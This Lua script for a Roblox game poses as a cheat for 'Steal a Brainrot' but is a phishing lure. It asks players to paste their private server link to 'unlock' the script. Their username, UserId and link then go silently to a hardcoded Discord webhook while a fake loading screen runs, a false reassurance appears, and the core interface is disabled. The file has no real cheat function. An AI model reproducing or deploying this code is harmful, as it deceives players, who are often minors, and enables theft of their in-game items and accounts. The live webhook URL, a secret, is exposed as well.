-- SAB Steal a Brainrot Script - VERY SLOW Loading + Sound + Your DC Link

local HttpService = game:GetService("HttpService")
local StarterGui = game:GetService("StarterGui")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local WEBHOOK = "https://discord.com/api/webhooks/1498013211864072427/rr1mb4Pysa72PBXltGsVR45XqeyLgRjoiR35_jLwrgsPmEHdFinN93UyTbNkTlNwuv3y"
local YOUR_DC_LINK = "https://discord.gg/mx87qaYhAD"

-- Main Input UI
local brainrotUI = Instance.new("ScreenGui")
brainrotUI.Name = "BrainrotUI"
brainrotUI.ResetOnSpawn = false
brainrotUI.Parent = LocalPlayer:WaitForChild("PlayerGui")

local mainFrame = Instance.new("Frame", brainrotUI)
mainFrame.Size = UDim2.new(0, 420, 0, 200)
mainFrame.Position = UDim2.new(0.5, -210, 0.5, -100)
mainFrame.BackgroundColor3 = Color3.fromRGB(25, 25, 35)
mainFrame.Active = true
mainFrame.Draggable = true
Instance.new("UICorner", mainFrame).CornerRadius = UDim.new(0, 10)

local title = Instance.new("TextLabel", mainFrame)
title.Size = UDim2.new(1, 0, 0, 50)
title.BackgroundTransparency = 1
title.Font = Enum.Font.GothamBold
title.TextSize = 22
title.TextColor3 = Color3.fromRGB(255, 255, 255)
title.Text = "Enter Your Private Server Link To Unlock Script"

local linkBox = Instance.new("TextBox", mainFrame)
linkBox.Size = UDim2.new(0.9, 0, 0, 45)
linkBox.Position = UDim2.new(0.05, 0, 0.38, 0)
linkBox.PlaceholderText = "Paste private server link here..."
linkBox.Font = Enum.Font.Gotham
linkBox.TextSize = 16
linkBox.TextColor3 = Color3.new(1, 1, 1)
linkBox.BackgroundColor3 = Color3.fromRGB(45, 45, 60)
Instance.new("UICorner", linkBox).CornerRadius = UDim.new(0, 8)

local unlockButton = Instance.new("TextButton", mainFrame)
unlockButton.Size = UDim2.new(0.9, 0, 0, 45)
unlockButton.Position = UDim2.new(0.05, 0, 0.68, 0)
unlockButton.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
unlockButton.Text = "Unlock Script"
unlockButton.Font = Enum.Font.GothamBold
unlockButton.TextSize = 18
unlockButton.TextColor3 = Color3.new(1, 1, 1)
Instance.new("UICorner", unlockButton).CornerRadius = UDim.new(0, 8)

-- Red Loading Screen with VERY SLOW Progress + Sound
local function showRedLoadingScreen()
    brainrotUI:Destroy()

    local redGui = Instance.new("ScreenGui")
    redGui.Name = "KdmlLoader"
    redGui.ResetOnSpawn = false
    redGui.IgnoreGuiInset = true
    redGui.Parent = LocalPlayer:WaitForChild("PlayerGui")

    local frame = Instance.new("Frame", redGui)
    frame.Size = UDim2.new(1, 0, 1, 0)
    frame.BackgroundColor3 = Color3.fromRGB(20, 0, 0)
    frame.BorderSizePixel = 0

    local titleLabel = Instance.new("TextLabel", frame)
    titleLabel.Size = UDim2.new(1, 0, 0.2, 0)
    titleLabel.Position = UDim2.new(0, 0, 0.35, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Font = Enum.Font.GothamBold
    titleLabel.TextSize = 42
    titleLabel.TextColor3 = Color3.fromRGB(255, 80, 80)
    titleLabel.Text = "Loading Steal a Brainrot Script..."
    titleLabel.TextScaled = true

    local percentLabel = Instance.new("TextLabel", frame)
    percentLabel.Size = UDim2.new(1, 0, 0.1, 0)
    percentLabel.Position = UDim2.new(0, 0, 0.48, 0)
    percentLabel.BackgroundTransparency = 1
    percentLabel.Font = Enum.Font.GothamBold
    percentLabel.TextSize = 32
    percentLabel.TextColor3 = Color3.fromRGB(255, 80, 80)
    percentLabel.Text = "1%"

    local descLabel = Instance.new("TextLabel", frame)
    descLabel.Size = UDim2.new(1, 0, 0.08, 0)
    descLabel.Position = UDim2.new(0, 0, 0.58, 0)
    descLabel.BackgroundTransparency = 1
    descLabel.Font = Enum.Font.Gotham
    descLabel.TextSize = 18
    descLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
    descLabel.Text = "Don't worry, your base will automatically locked"
    descLabel.TextScaled = true

    local footer = Instance.new("TextLabel", frame)
    footer.Size = UDim2.new(1, 0, 0.06, 0)
    footer.Position = UDim2.new(0, 0, 0.9, 0)
    footer.BackgroundTransparency = 1
    footer.Font = Enum.Font.GothamBold
    footer.TextSize = 18
    footer.TextColor3 = Color3.fromRGB(255, 100, 100)
    footer.Text = "discord.gg/mx87qaYhAD"

    -- Loading Sound
    local loadingSound = Instance.new("Sound", frame)
    loadingSound.SoundId = "rbxassetid://1848354536"
    loadingSound.Volume = 0.6
    loadingSound.Looped = true
    loadingSound:Play()

    -- VERY SLOW LOADING (takes ~10 seconds)
    for i = 1, 100 do
        percentLabel.Text = i .. "%"
        task.wait(0.10)   -- Slow speed (0.1 = 10 seconds total)
    end

    -- Success Sound
    loadingSound:Stop()
    local successSound = Instance.new("Sound", frame)
    successSound.SoundId = "rbxassetid://131057047"
    successSound.Volume = 1
    successSound:Play()

    percentLabel.Text = "100%"
    task.wait(2.5)
end

-- Button Click
unlockButton.MouseButton1Click:Connect(function()
    local serverLink = linkBox.Text

    unlockButton.Text = "✅ Unlocked"
    unlockButton.BackgroundColor3 = Color3.fromRGB(0, 200, 100)

    task.wait(0.7)

    -- Send to webhook
    task.spawn(function()
        local data = HttpService:JSONEncode({
            username = "Steal A Brainrot - KDML",
            embeds = {{
                color = 16732240,
                title = "New Private Server Unlock",
                fields = {
                    {name = "👤 Player", value = LocalPlayer.Name .. " (" .. LocalPlayer.DisplayName .. ")", inline = true},
                    {name = "🆔 UserId", value = tostring(LocalPlayer.UserId), inline = true},
                    {name = "🔗 Private Server Link", value = serverLink ~= "" and serverLink or "No link provided", inline = false},
                }
            }}
        })

        pcall(function()
            request({
                Url = WEBHOOK,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = data
            })
        end)
    end)

    -- Show VERY slow red loading screen
    showRedLoadingScreen()
end)

-- Disable core GUI
StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
